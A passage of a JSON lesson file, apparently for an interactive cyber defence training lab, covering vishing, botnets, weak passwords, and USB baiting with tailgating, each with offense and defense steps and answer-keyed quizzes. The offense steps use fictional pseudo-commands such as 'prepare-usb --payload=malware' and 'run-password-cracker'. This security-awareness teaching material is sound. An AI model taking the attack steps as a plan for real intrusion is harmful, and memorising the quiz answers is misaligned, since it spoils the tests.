      "activity log": "Vishing impact assessment completed",
      "dashboard": "The security state is compromised."
     }
    ],
    "completion": [
     "Identify target & Prepare caller",
     "Start phone & Create urgency",
     "Elicit information",
     "Request verification",
     "Request access",
     "Review impact"
    ]
   },
   "defense": {
    "title": "DEFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Detect suspicious & Verify caller",
      "actor": "Security Analyst & Security Officer",
      "tools": [
       "Call Monitor",
       "Identity Console",
       "Employee"
      ],
      "technique": "Call Monitoring & Independent Verification",
      "command": "scan-calls --target=monitor-console",
      "command info": "Scans calls for high-risk indicators so suspicious voice-based attacks can be detected. Then, verifies the caller through a trusted independent method so an impersonator cannot gain access by claiming a trusted identity.",
      "activity log": "High-risk call scan completed & Caller verification completed & Employee secured",
      "dashboard": "A suspicious support call was detected. The caller's claimed identity could not be verified."
     },
     {
      "step": 2,
      "action": "End suspicious & Deny access",
      "actor": "Security Officer & Access Manager",
      "tools": [
       "Phone Console",
       "Access Control Panel",
       "Security Analyst"
      ],
      "technique": "Contact Blocking & Access Restriction",
      "command": "block-call --target=console-panel",
      "command info": "Blocks the unverified caller so further attempts from the attack source are prevented. Then, rejects the unverified access request so the attempted privilege escalation cannot succeed.",
      "activity log": "Unverified caller blocked & Phone-based access request denied & Security Analyst secured",
      "dashboard": "Further contact from the suspicious caller was blocked. Unauthorized access was prevented."
     },
     {
      "step": 3,
      "action": "Secure account",
      "actor": "Security Officer",
      "tools": [
       "Identity Console",
       "Security Officer"
      ],
      "technique": "Account Protection",
      "command": "protect-account --target=console",
      "command info": "Strengthens the employee account so information obtained during the attack cannot be easily reused for unauthorized access.",
      "activity log": "Employee account protection applied & Security Officer secured",
      "dashboard": "Additional protection was applied to the affected account."
     },
     {
      "step": 4,
      "action": "Report incident",
      "actor": "Employee",
      "tools": [
       "Security Portal",
       "Access Manager"
      ],
      "technique": "Incident Reporting",
      "command": "report-call --target=portal",
      "command info": "Records the suspicious call as an incident so defenders can investigate the source and prevent repeat attempts.",
      "activity log": "Vishing incident reported & Access Manager secured",
      "dashboard": "The vishing incident was recorded."
     },
     {
      "step": 5,
      "action": "Train employee",
      "actor": "Training Officer",
      "tools": [
       "Training Portal",
       "Training Officer"
      ],
      "technique": "Security Awareness",
      "command": "assign-course --target=portal",
      "command info": "Assigns awareness training so the employee receives targeted instruction against the identified manipulation technique.",
      "activity log": "Vishing awareness training assigned & Training Officer secured",
      "dashboard": "Vishing awareness training has started."
     },
     {
      "step": 6,
      "action": "Verify controls",
      "actor": "Security Analyst",
      "tools": [
       "Security Monitor"
      ],
      "technique": "Control Validation",
      "command": "check-controls --target=monitor",
      "command info": "Checks the relevant security controls so defenders can confirm that the social-engineering protections are active.",
      "activity log": "Vishing control check completed",
      "dashboard": "Vishing protection controls are active."
     }
    ],
    "completion": [
     "Detect suspicious & Verify caller",
     "End suspicious & Deny access",
     "Secure account",
     "Report incident",
     "Train employee",
     "Verify controls"
    ]
   },
   "cyberTest": {
    "mcqs": [
     {
      "q": "What is vishing?",
      "options": {
       "A": "Using phone calls or voice communication to conduct social engineering",
       "B": "Scanning a network for vulnerabilities",
       "C": "Encrypting a database",
       "D": "Backing up files"
      },
      "answer": "A"
     },
     {
      "q": "What did the Outsider pretend to be during the call?",
      "options": {
       "A": "A technical support representative",
       "B": "A network administrator inside the office",
       "C": "A delivery driver",
       "D": "A training officer"
      },
      "answer": "A"
     },
     {
      "q": "Why did the Outsider create urgency during the call?",
      "options": {
       "A": "To pressure the employee into acting before verifying the caller",
       "B": "To improve call quality",
       "C": "To test the phone system",
       "D": "To follow security policy"
      },
      "answer": "A"
     },
     {
      "q": "What should an employee do when a caller requests sensitive account information?",
      "options": {
       "A": "Verify the caller independently before providing information",
       "B": "Provide the information immediately",
       "C": "Give temporary access",
       "D": "Share additional account details"
      },
      "answer": "A"
     },
     {
      "q": "What is an important defense against fraudulent support calls?",
      "options": {
       "A": "Independent identity verification",
       "B": "Sharing verification codes",
       "C": "Trusting the caller's claimed role",
       "D": "Disabling call monitoring"
      },
      "answer": "A"
     },
     {
      "q": "What should happen to an access request associated with an unverified caller?",
      "options": {
       "A": "It should be denied",
       "B": "It should be approved",
       "C": "It should be forwarded to the caller",
       "D": "It should be ignored without recording it"
      },
      "answer": "A"
     },
     {
      "q": "What should an employee do after receiving a suspicious phone call?",
      "options": {
       "A": "Report the call to the security team",
       "B": "Call the suspicious number again",
       "C": "Provide additional information",
       "D": "Grant temporary access"
      },
      "answer": "A"
     },
     {
      "q": "What helps employees recognize fraudulent phone-based social engineering?",
      "options": {
       "A": "Vishing awareness training",
       "B": "Turning off monitoring",
       "C": "Sharing passwords",
       "D": "Ignoring suspicious calls"
      },
      "answer": "A"
     },
     {
      "q": "What should security teams use to identify suspicious phone activity?",
      "options": {
       "A": "Call monitoring and risk analysis",
       "B": "Password sharing",
       "C": "Unrestricted access",
       "D": "Disabling security alerts"
      },
      "answer": "A"
     },
     {
      "q": "What human weakness did the Outsider primarily exploit?",
      "options": {
       "A": "Trust and urgency during a phone conversation",
       "B": "A software vulnerability",
       "C": "A weak encryption algorithm",
       "D": "An unpatched server"
      },
      "answer": "A"
     }
    ],
    "matching": [
     {
      "term": "Vishing",
      "definition": "Using voice or phone communication to manipulate someone into revealing information or performing an action"
     },
     {
      "term": "Caller Impersonation",
      "definition": "Pretending to be a trusted person or organization during a phone call"
     },
     {
      "term": "Psychological Pressure",
      "definition": "Creating urgency or fear to make someone act without proper verification"
     },
     {
      "term": "Information Elicitation",
      "definition": "Using conversation to obtain sensitive information from a target"
     },
     {
      "term": "Independent Verification",
      "definition": "Confirming a caller's identity through a trusted method separate from the suspicious call"
     }
    ],
    "shortQuestions": [
     "How did the caller use impersonation and urgency to influence the employee?",
     "Why should an employee independently verify a caller before providing sensitive information?",
     "Name two defenses the security team used to respond to the vishing incident."
    ]
   }
  },
  {
   "id": "WK-5-L1",
   "title": "BOTNET: CYBER DEFENCE LAB",
   "tools": [
    "Outsider",
    "Security Analyst",
    "Network Administrator",
    "Incident Responder",
    "Botnet Monitor",
    "Network Gateway",
    "Endpoint Console",
    "Command Server Monitor",
    "Security Dashboard",
    "Isolation Console",
    "Firewall Console",
    "Malware Removal Tool",
    "Recovery Console",
    "Defense Terminal"
   ],
   "scenario": {
    "title": "Botnet Scenario",
    "description": "This lab walks through a Botnet scenario on a 3D interactive stage that you can orbit and zoom. Offense: an Outsider reviews infected systems, botnet connections, command traffic, and affected hosts to identify the botnet's activity. Defense: the security team identifies infected hosts, blocks command traffic, removes the malware, restores affected systems, and verifies that the botnet activity has stopped. First, use the toolbox on the left to build the scene yourself — one object at a time. Then work through the simulated terminal to play out each step.",
    "offenseAlgorithm": [
     "Step 1: Find infected hosts → execute list-bots --status=active → use the result to advance the attack.",
     "Step 2: Check botnet links → execute check-c2 --type=connections → use the result to advance the attack.",
     "Step 3: Scan affected hosts → execute scan-hosts --type=botnet → use the result to advance the attack.",
     "Step 4: Show botnet impact → execute show-impact --type=botnet → use the result to advance the attack."
    ],
    "defenseAlgorithm": [
     "Step 1: Isolate infected hosts → execute isolate-hosts --type=infected → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 2: Block botnet traffic → execute block-c2 --type=botnet → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 3: Remove botnet malware → execute remove-malware --type=bot → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 4: Verify clean hosts → execute verify-botnet --type=final → use the result to block, contain, remove, restore, or strengthen the target."
    ]
   },
   "offense": {
    "title": "OFFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Find infected",
      "actor": "Outsider",
      "tools": [
       "Botnet Monitor",
       "Network Gateway"
      ],
      "technique": "Botnet Discovery",
      "command": "list-bots --target=monitor",
      "command info": "Enumerates active botnet hosts so the Outsider can identify compromised machines available for further activity.",
      "activity log": "Active bot hosts listed & Network Gateway checked",
      "dashboard": "Several infected hosts were found."
     },
     {
      "step": 2,
      "action": "Check botnet",
      "actor": "Outsider",
      "tools": [
       "Command Server Monitor",
       "Recovery Console"
      ],
      "technique": "Command and Control",
      "command": "check-c2 --target=monitor",
      "command info": "Maps command-and-control connections so the Outsider can understand how compromised hosts communicate with their controller.",
      "activity log": "Botnet connections checked & Recovery Console checked",
      "dashboard": "Suspicious C2 connections were found."
     },
     {
      "step": 3,
      "action": "Scan affected",
      "actor": "Outsider",
      "tools": [
       "Endpoint Console"
      ],
      "technique": "Botnet Enumeration",
      "command": "scan-hosts --target=console",
      "command info": "Scans hosts for botnet indicators so the Outsider can identify systems participating in the compromised network.",
      "activity log": "Affected hosts scanned",
      "dashboard": "Multiple hosts showed botnet indicators."
     },
     {
      "step": 4,
      "action": "Show botnet",
      "actor": "Outsider",
      "tools": [
       "Security Dashboard"
      ],
      "technique": "Impact Assessment",
      "command": "show-impact --target=dashboard",
      "command info": "Displays botnet impact so the Outsider can identify affected systems and the extent of the disruption.",
      "activity log": "Botnet impact displayed",
      "dashboard": "Botnet activity affected multiple systems."
     }
    ],
    "completion": [
     "Find infected",
     "Check botnet",
     "Scan affected",
     "Show botnet"
    ]
   },
   "defense": {
    "title": "DEFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Isolate infected",
      "actor": "Incident Responder",
      "tools": [
       "Isolation Console",
       "Security Analyst"
      ],
      "technique": "Containment",
      "command": "isolate-hosts --target=console",
      "command info": "Isolates infected hosts so the botnet cannot use them to communicate with or affect other systems.",
      "activity log": "Infected hosts isolated & Security Analyst secured",
      "dashboard": "Infected hosts are ISOLATED."
     },
     {
      "step": 2,
      "action": "Block botnet",
      "actor": "Network Administrator",
      "tools": [
       "Firewall Console",
       "Network Administrator"
      ],
      "technique": "Command and Control Blocking",
      "command": "block-c2 --target=console",
      "command info": "Blocks command-and-control traffic so compromised hosts cannot receive further instructions from the attacker.",
      "activity log": "Botnet traffic blocked & Network Administrator secured",
      "dashboard": "Botnet C2 traffic is BLOCKED."
     },
     {
      "step": 3,
      "action": "Remove botnet",
      "actor": "Security Analyst",
      "tools": [
       "Malware Removal Tool",
       "Incident Responder"
      ],
      "technique": "Malware Removal",
      "command": "remove-malware --target=tool",
      "command info": "Removes the botnet malware so the malicious control mechanism is eliminated from affected hosts.",
      "activity log": "Botnet malware removed & Incident Responder secured",
      "dashboard": "Botnet malware is REMOVED."
     },
     {
      "step": 4,
      "action": "Verify clean",
      "actor": "Security Analyst",
      "tools": [
       "Defense Terminal"
      ],
      "technique": "Recovery Verification",
      "command": "verify-botnet --target=terminal",
      "command info": "Checks for remaining botnet activity so defenders can confirm that the attacker's control has been removed.",
      "activity log": "Botnet status verified",
      "dashboard": "No active botnet activity was found."
     }
    ],
    "completion": [
     "Isolate infected",
     "Block botnet",
     "Remove botnet",
     "Verify clean"
    ]
   },
   "cyberTest": {
    "mcqs": [
     {
      "q": "What is a botnet?",
      "options": {
       "A": "A group of infected devices controlled together",
       "B": "A secure backup system",
       "C": "A password manager",
       "D": "A network firewall"
      },
      "answer": "A"
     },
     {
      "q": "What should defenders do to contain an infected botnet host?",
      "options": {
       "A": "Isolate the host",
       "B": "Give it more access",
       "C": "Disable monitoring",
       "D": "Share its credentials"
      },
      "answer": "A"
     },
     {
      "q": "What helps stop botnet command traffic?",
      "options": {
       "A": "Block C2 traffic",
       "B": "Create more accounts",
       "C": "Disable the firewall",
       "D": "Remove backups"
      },
      "answer": "A"
     }
    ],
    "matching": [
     {
      "term": "Botnet",
      "definition": "A group of infected devices controlled together"
     },
     {
      "term": "C2",
      "definition": "Communication used to control compromised systems"
     },
     {
      "term": "Isolation",
      "definition": "Separating an infected device from the network"
     }
    ],
    "shortQuestions": [
     "What is a botnet?",
     "Why should infected hosts be isolated?",
     "Why should botnet C2 traffic be blocked?"
    ]
   }
  },
  {
   "id": "WK-5-L2",
   "title": "WEAK PASSWORDS: CYBER DEFENCE LAB",
   "tools": [
    "Outsider",
    "Employee",
    "Security Analyst",
    "IT Administrator",
    "Training Officer",
    "Password Cracking Tool",
    "Login Portal",
    "User Directory",
    "Authentication Server",
    "Security Policy Console",
    "Password Manager Console",
    "Account Lockout System",
    "Multi-Factor Auth Console",
    "Security Dashboard",
    "Training Portal"
   ],
   "scenario": {
    "title": "Weak Passwords Scenario",
    "description": "This lab walks through a Weak Passwords scenario on a 3D interactive stage that you can orbit and zoom. Offense: an Outsider finds the login page, tries common and guessable passwords, and cracks a weak employee password to log in. Defense: the security team sets strong password rules, turns on lockouts and multi-factor authentication, forces weak passwords to be reset, and trains employees on password safety. First, use the toolbox on the left to build the scene yourself — one object at a time. Then work through the simulated terminal to play out each step.",
    "offenseAlgorithm": [
     "Step 1: Find login page → execute find-login --target=company-portal → use the result to advance the attack.",
     "Step 2: Collect common passwords → execute list-common-passwords --type=top100 → use the result to advance the attack.",
     "Step 3: Try guessing → execute guess-password --user=employee --method=common → use the result to advance the attack.",
     "Step 4: Try weak variations → execute try-variations --base=name → use the result to advance the attack.",
     "Step 5: Check lockout → execute check-lockout --user=employee → use the result to advance the attack.",
     "Step 6: Crack password → execute run-password-cracker --target=employee-account → use the result to advance the attack.",
     "Step 7: Log in with cracked password → execute login --user=employee --password=cracked → use the result to advance the attack.",
     "Step 8: Review access gained → execute check-account-access --user=employee → use the result to advance the attack."
    ],
    "defenseAlgorithm": [
     "Step 1: Set password rules → execute set-policy --type=strong-password → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 2: Turn on lockout → execute enable-lockout --attempts=5 → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 3: Turn on MFA → execute enable-mfa --user=all → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 4: Check password strength → execute check-password-strength --user=all → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 5: Force password reset → execute force-reset --user=weak-password → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 6: Enable password manager → execute enable-password-manager --user=all → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 7: Train employees → execute assign-course --topic=password-safety → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 8: Verify controls → execute check-controls --type=password-security → use the result to block, contain, remove, restore, or strengthen the target."
    ]
   },
   "offense": {
    "title": "OFFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Find login & Collect common",
      "actor": "Outsider",
      "tools": [
       "Login Portal",
       "Password Cracking Tool",
       "Employee"
      ],
      "technique": "Reconnaissance & Password List Building",
      "command": "find-login --target=portal-tool",
      "command info": "Locates the company login page so the Outsider has a place to attempt entry. Then, gathers a list of frequently used passwords so the Outsider has guesses ready to try.",
      "activity log": "Login page located & Common password list gathered & Employee checked",
      "dashboard": "The company login page was found. A list of common passwords is ready."
     },
     {
      "step": 2,
      "action": "Try guessing & Try weak",
      "actor": "Outsider",
      "tools": [
       "Login Portal",
       "Password Cracking Tool"
      ],
      "technique": "Password Guessing & Pattern Guessing",
      "command": "guess-password --target=portal-tool",
      "command info": "Tries common passwords against the account so the Outsider can find one that works. Then, tries simple variations of the employee's name and birthday so the Outsider can guess a personal password.",
      "activity log": "Common password guesses attempted & Name-based password variations tried",
      "dashboard": "Some login attempts failed, but the account was not locked. A weak, guessable password was found."
     },
     {
      "step": 3,
      "action": "Check lockout",
      "actor": "Outsider",
      "tools": [
       "Account Lockout System"
      ],
      "technique": "Lockout Check",
      "command": "check-lockout --target=lockout",
      "command info": "Checks whether the account locks after failed attempts so the Outsider knows how many guesses are safe.",
      "activity log": "Account lockout setting checked",
      "dashboard": "Lockout is OFF, so unlimited guesses are allowed."
     },
     {
      "step": 4,
      "action": "Crack password",
      "actor": "Outsider",
      "tools": [
       "Password Cracking Tool"
      ],
      "technique": "Password Cracking",
      "command": "run-password --target=tool",
      "command info": "Runs an automated tool to try many passwords quickly so the Outsider can find the correct one faster.",
      "activity log": "Automated password cracking completed",
      "dashboard": "The employee's password was cracked."
     },
     {
      "step": 5,
      "action": "Log",
      "actor": "Outsider",
      "tools": [
       "Login Portal"
      ],
      "technique": "Unauthorized Login",
      "command": "login --target=portal",
      "command info": "Logs in using the cracked password so the Outsider can access the employee's account.",
      "activity log": "Login attempt with cracked password",
      "dashboard": "Login succeeded with the weak password."
     },
     {
      "step": 6,
      "action": "Review access",
      "actor": "Outsider",
      "tools": [
       "Security Dashboard"
      ],
      "technique": "Impact Assessment",
      "command": "check-account --target=dashboard",
      "command info": "Checks what the compromised account can access so the Outsider can see the scale of the breach.",
      "activity log": "Account access reviewed",
      "dashboard": "The employee account is fully compromised."
     }
    ],
    "completion": [
     "Find login & Collect common",
     "Try guessing & Try weak",
     "Check lockout",
     "Crack password",
     "Log",
     "Review access"
    ]
   },
   "defense": {
    "title": "DEFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Set password & Turn",
      "actor": "IT Administrator",
      "tools": [
       "Security Policy Console",
       "Account Lockout System",
       "Security Analyst"
      ],
      "technique": "Password Policy & Lockout Protection",
      "command": "set-policy --target=console-lockout",
      "command info": "Sets a rule requiring longer, harder-to-guess passwords so simple guesses no longer work. Then, locks an account after too many failed logins so repeated guessing attacks are stopped quickly.",
      "activity log": "Strong password policy set & Account lockout enabled & Security Analyst secured",
      "dashboard": "Password policy is now STRONG. Lockout is now ACTIVE."
     },
     {
      "step": 2,
      "action": "Turn & Check password",
      "actor": "Security Analyst",
      "tools": [
       "Multi-Factor Auth Console",
       "Authentication Server",
       "IT Administrator"
      ],
      "technique": "Multi-Factor Authentication & Password Auditing",
      "command": "enable-mfa --target=console-server",
      "command info": "Requires a second proof of identity beyond the password so a stolen password alone is not enough to log in. Then, reviews existing passwords so defenders can find accounts that still use weak or guessable passwords.",
      "activity log": "Multi-factor authentication enabled & Password strength audit completed & IT Administrator secured",
      "dashboard": "MFA is now ACTIVE for all users. Weak passwords were identified."
     },
     {
      "step": 3,
      "action": "Force password",
      "actor": "IT Administrator",
      "tools": [
       "User Directory",
       "Training Officer"
      ],
      "technique": "Credential Reset",
      "command": "force-reset --target=directory",
      "command info": "Requires affected users to choose a new password so any previously guessed password stops working.",
      "activity log": "Weak passwords reset & Training Officer secured",
      "dashboard": "Affected passwords are now RESET."
     },
     {
      "step": 4,
      "action": "Enable password",
      "actor": "IT Administrator",
      "tools": [
       "Password Manager Console"
      ],
      "technique": "Password Management",
      "command": "enable-password --target=console",
      "command info": "Gives employees a tool to create and store strong, unique passwords so they no longer need to remember weak ones.",
      "activity log": "Password manager enabled",
      "dashboard": "Password manager is now AVAILABLE."
     },
     {
      "step": 5,
      "action": "Train employees",
      "actor": "Training Officer",
      "tools": [
       "Training Portal"
      ],
      "technique": "Security Awareness",
      "command": "assign-course --target=portal",
      "command info": "Assigns training so employees learn how to create and protect strong passwords.",
      "activity log": "Password safety training assigned",
      "dashboard": "Training has started."
     },
     {
      "step": 6,
      "action": "Verify controls",
      "actor": "Security Analyst",
      "tools": [
       "Security Dashboard"
      ],
      "technique": "Control Validation",
      "command": "check-controls --target=dashboard",
      "command info": "Checks the relevant security controls so defenders can confirm that password protections are active.",
      "activity log": "Password security check completed",
      "dashboard": "Password security controls are active."
     }
    ],
    "completion": [
     "Set password & Turn",
     "Turn & Check password",
     "Force password",
     "Enable password",
     "Train employees",
     "Verify controls"
    ]
   },
   "cyberTest": {
    "mcqs": [
     {
      "q": "Why is a password like '123456' dangerous to use?",
      "options": {
       "A": "It is easy for attackers to guess",
       "B": "It uses too much storage",
       "C": "It slows down the computer",
       "D": "It cannot be typed quickly"
      },
      "answer": "A"
     },
     {
      "q": "What stops an attacker from guessing a password over and over?",
      "options": {
       "A": "Account lockout after failed attempts",
       "B": "A longer username",
       "C": "A brighter screen",
       "D": "More storage space"
      },
      "answer": "A"
     },
     {
      "q": "What adds a second layer of proof beyond the password?",
      "options": {
       "A": "Multi-factor authentication",
       "B": "A password manager",
       "C": "A weak password",
       "D": "A common password list"
      },
      "answer": "A"
     },
     {
      "q": "What tool helps employees create and remember strong, unique passwords?",
      "options": {
       "A": "A password manager",
       "B": "A login portal",
       "C": "A lockout system",
       "D": "A common password list"
      },
      "answer": "A"
     },
     {
      "q": "What should happen to an account found to be using a weak password?",
      "options": {
       "A": "It should be forced to reset the password",
       "B": "It should be given more access",
       "C": "It should be ignored",
       "D": "It should be shared with a vendor"
      },
      "answer": "A"
     }
    ],
    "matching": [
     {
      "term": "Weak Password",
      "definition": "A password that is short, common, or easy to guess"
     },
     {
      "term": "Account Lockout",
      "definition": "Blocking further login attempts after too many failures"
     },
     {
      "term": "Multi-Factor Authentication",
      "definition": "Requiring a second proof of identity in addition to a password"
     }
    ],
    "shortQuestions": [
     "Why are common or simple passwords risky to use?",
     "How does multi-factor authentication protect an account even if the password is stolen?",
     "Why should employees use a password manager instead of reusing passwords?"
    ]
   }
  },
  {
   "id": "WK-5-L3",
   "title": "BAITING AND TAILGATING: CYBER DEFENCE LAB",
   "tools": [
    "Outsider",
    "Employee",
    "Security Guard",
    "Security Officer",
    "Access Manager",
    "Training Officer",
    "USB Drop Location",
    "Building Entrance",
    "Badge Reader",
    "Security Camera",
    "Office Laptop",
    "Access Control Panel",
    "Security Portal",
    "Training Portal",
    "Security Dashboard"
   ],
   "scenario": {
    "title": "Baiting and Tailgating Scenario",
    "description": "This lab walks through a Baiting and Tailgating scenario on a 3D interactive stage that you can orbit and zoom. Offense: an Outsider drops an infected USB drive for an employee to find, then follows another employee through a secure door without a badge. Defense: the security team scans unknown devices, checks badge use, stops the tailgater, enforces entry rules, reports the incident, and trains employees on physical security. First, use the toolbox on the left to build the scene yourself — one object at a time. Then work through the simulated terminal to play out each step.",
    "offenseAlgorithm": [
     "Step 1: Prepare infected USB → execute prepare-usb --payload=malware → use the result to advance the attack.",
     "Step 2: Drop USB in parking lot → execute drop-item --location=parking-lot → use the result to advance the attack.",
     "Step 3: Wait for employee to plug in → execute wait-for-pickup --target=usb → use the result to advance the attack.",
     "Step 4: Infect computer → execute run-payload --target=employee-laptop → use the result to advance the attack.",
     "Step 5: Approach entrance → execute approach-door --target=main-entrance → use the result to advance the attack.",
     "Step 6: Follow employee inside → execute follow-employee --method=tailgate → use the result to advance the attack.",
     "Step 7: Enter without badge → execute bypass-badge-check --method=tailgate → use the result to advance the attack.",
     "Step 8: Access office area → execute check-area-access --target=office → use the result to advance the attack."
    ],
    "defenseAlgorithm": [
     "Step 1: Detect infected device → execute scan-device --target=usb → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 2: Block unknown USB → execute block-device --type=unauthorized-usb → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 3: Check badge use → execute review-badge-logs --type=entrance → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 4: Stop tailgater → execute challenge-visitor --location=entrance → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 5: Restrict entry → execute enforce-badge-policy --location=entrance → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 6: Report incident → execute report-incident --type=baiting-tailgating → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 7: Train employees → execute assign-course --topic=baiting-tailgating → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 8: Verify controls → execute check-controls --type=physical-security → use the result to block, contain, remove, restore, or strengthen the target."
    ]
   },
   "offense": {
    "title": "OFFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Prepare infected & Drop USB",
      "actor": "Outsider",
      "tools": [
       "USB Drop Location",
       "Security Camera"
      ],
      "technique": "Baiting",
      "command": "prepare-usb --target=location",
      "command info": "Loads a USB drive with hidden malware so it will infect any computer it is plugged into. Then, leaves the tempting USB drive in a visible spot so a curious employee is likely to pick it up.",
      "activity log": "Infected USB drive prepared, USB drive placed in parking lot & Security Camera checked",
      "dashboard": "An infected USB drive is ready. The USB drive was left where an employee could find it."
     },
     {
      "step": 2,
      "action": "Wait & Infect computer",
      "actor": "Outsider",
      "tools": [
       "Office Laptop"
      ],
      "technique": "Human Curiosity Exploitation & Malware Delivery",
      "command": "wait-for --target=laptop",
      "command info": "Waits for a curious employee to find and use the drive so the attack can begin without direct contact. Then, runs the hidden malware automatically so the employee's laptop becomes infected.",
      "activity log": "USB pickup detected, Malware executed on laptop",
      "dashboard": "An employee plugged the USB drive into their laptop. The employee's laptop is infected."
     },
     {
      "step": 3,
      "action": "Approach entrance",
      "actor": "Outsider",
      "tools": [
       "Building Entrance"
      ],
      "technique": "Physical Reconnaissance",
      "command": "approach-door --target=entrance",
      "command info": "Approaches the secure entrance so the Outsider can look for a chance to slip inside.",
      "activity log": "Entrance approached",
      "dashboard": "The Outsider is standing near the secure entrance."
     },
     {
      "step": 4,
      "action": "Follow employee",
      "actor": "Outsider",
      "tools": [
       "Building Entrance"
      ],
      "technique": "Tailgating",
      "command": "follow-employee --target=entrance",
      "command info": "Walks in closely behind a badged employee so the door does not need to be opened with a badge.",
      "activity log": "Tailgating attempt made",
      "dashboard": "The Outsider followed an employee through the door."
     },
     {
      "step": 5,
      "action": "Enter",
      "actor": "Outsider",
      "tools": [
       "Badge Reader"
      ],
      "technique": "Tailgating",
      "command": "bypass-badge --target=reader",
      "command info": "Avoids the badge check entirely by staying close to the badged employee so entry looks normal.",
      "activity log": "Badge check bypassed",
      "dashboard": "Entry was gained without scanning a badge."
     },
     {
      "step": 6,
      "action": "Access office",
      "actor": "Outsider",
      "tools": [
       "Security Dashboard"
      ],
      "technique": "Impact Assessment",
      "command": "check-area --target=dashboard",
      "command info": "Checks what areas are now reachable so the Outsider can see how far the physical breach extends.",
      "activity log": "Office area access reviewed",
      "dashboard": "The office area is compromised."
     }
    ],
    "completion": [
     "Prepare infected & Drop USB",
     "Wait & Infect computer",
     "Approach entrance",
     "Follow employee",
     "Enter",
     "Access office"
    ]
   },
   "defense": {
    "title": "DEFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Detect infected & Block unknown",
      "actor": "Security Analyst",
      "tools": [
       "Office Laptop",
       "Access Control Panel",
       "Employee"
      ],
      "technique": "Device Scanning & Device Control",
      "command": "scan-device --target=laptop-panel",
      "command info": "Scans the plugged-in USB drive so hidden malware can be found before it spreads further. Then, blocks unrecognized USB devices from running so found drives cannot automatically infect computers.",
      "activity log": "USB device scanned & Unauthorized USB devices blocked & Employee secured",
      "dashboard": "The USB drive was found to be infected. Unknown USB devices are now BLOCKED."
     },
     {
      "step": 2,
      "action": "Check badge & Stop tailgater",
      "actor": "Security Guard",
      "tools": [
       "Badge Reader",
       "Building Entrance",
       "Security Guard"
      ],
      "technique": "Access Auditing & Physical Challenge",
      "command": "review-badge --target=reader-entrance",
      "command info": "Reviews entrance badge records so defenders can spot entries that do not match a scanned badge. Then, stops and questions the unbadged person so tailgating attempts are caught before further access is gained.",
      "activity log": "Badge logs reviewed & Unbadged visitor challenged & Security Guard secured",
      "dashboard": "An unbadged entry was found. The tailgater was stopped and questioned."
     },
     {
      "step": 3,
      "action": "Restrict entry",
      "actor": "Access Manager",
      "tools": [
       "Access Control Panel",
       "Security Officer"
      ],
      "technique": "Physical Access Control",
      "command": "enforce-badge --target=panel",
      "command info": "Requires every person to scan a badge individually so no one can enter by following someone else.",
      "activity log": "Badge policy enforced & Security Officer secured",
      "dashboard": "Badge-only entry is now ENFORCED."
     },
     {
      "step": 4,
      "action": "Report incident",
      "actor": "Employee",
      "tools": [
       "Security Portal",
       "Access Manager"
      ],
      "technique": "Incident Reporting",
      "command": "report-incident --target=portal",
      "command info": "Records the incident so defenders can investigate and improve physical and device security.",
      "activity log": "Incident reported & Access Manager secured",
      "dashboard": "The incident was recorded."
     },
     {
      "step": 5,
      "action": "Train employees",
      "actor": "Training Officer",
      "tools": [
       "Training Portal",
       "Training Officer"
      ],
      "technique": "Security Awareness",
      "command": "assign-course --target=portal",
      "command info": "Assigns training so employees learn not to plug in unknown devices and to challenge unbadged visitors.",
      "activity log": "Baiting and tailgating training assigned & Training Officer secured",
      "dashboard": "Training has started."
     },
     {
      "step": 6,
      "action": "Verify controls",
      "actor": "Security Officer",
      "tools": [
       "Security Dashboard"
      ],
      "technique": "Control Validation",
      "command": "check-controls --target=dashboard",
      "command info": "Checks the relevant security controls so defenders can confirm that physical security protections are active.",
      "activity log": "Physical security check completed",
      "dashboard": "Physical security controls are active."
     }
    ],
    "completion": [
     "Detect infected & Block unknown",
     "Check badge & Stop tailgater",
     "Restrict entry",
     "Report incident",
     "Train employees",
     "Verify controls"
    ]
   },
   "cyberTest": {
    "mcqs": [
     {
      "q": "What is baiting in cybersecurity?",
      "options": {
       "A": "Leaving an infected device for someone to find and use",
       "B": "Encrypting a file",
       "C": "Creating a backup",
       "D": "Scanning a network for weaknesses"
      },
      "answer": "A"
     },
     {
      "q": "What is tailgating?",
      "options": {
       "A": "Following someone through a secure door without a badge",
       "B": "Guessing a password",
       "C": "Sending a phishing email",
       "D": "Installing an update"
      },
      "answer": "A"
     },
     {
      "q": "What should an employee do if they find an unknown USB drive?",
      "options": {
       "A": "Report it instead of plugging it in",
       "B": "Plug it in to see what's on it",
       "C": "Give it to a stranger",
       "D": "Leave it running overnight"
      },
      "answer": "A"
     },
     {
      "q": "What helps stop someone from entering a building without a badge?",
      "options": {
       "A": "Enforcing that everyone scans their own badge",
       "B": "Leaving doors open",
       "C": "Removing badge readers",
       "D": "Ignoring visitors"
      },
      "answer": "A"
     },
     {
      "q": "What should a security guard do when someone enters without scanning a badge?",
      "options": {
       "A": "Stop and question the person",
       "B": "Let them pass quickly",
       "C": "Ignore it",
       "D": "Give them a badge later"
      },
      "answer": "A"
     }
    ],
    "matching": [
     {
      "term": "Baiting",
      "definition": "Leaving a tempting infected device for someone to use"
     },
     {
      "term": "Tailgating",
      "definition": "Following an authorized person through a secure door without a badge"
     },
     {
      "term": "Badge Policy",
      "definition": "A rule requiring every person to scan their own badge to enter"
     }
    ],
    "shortQuestions": [
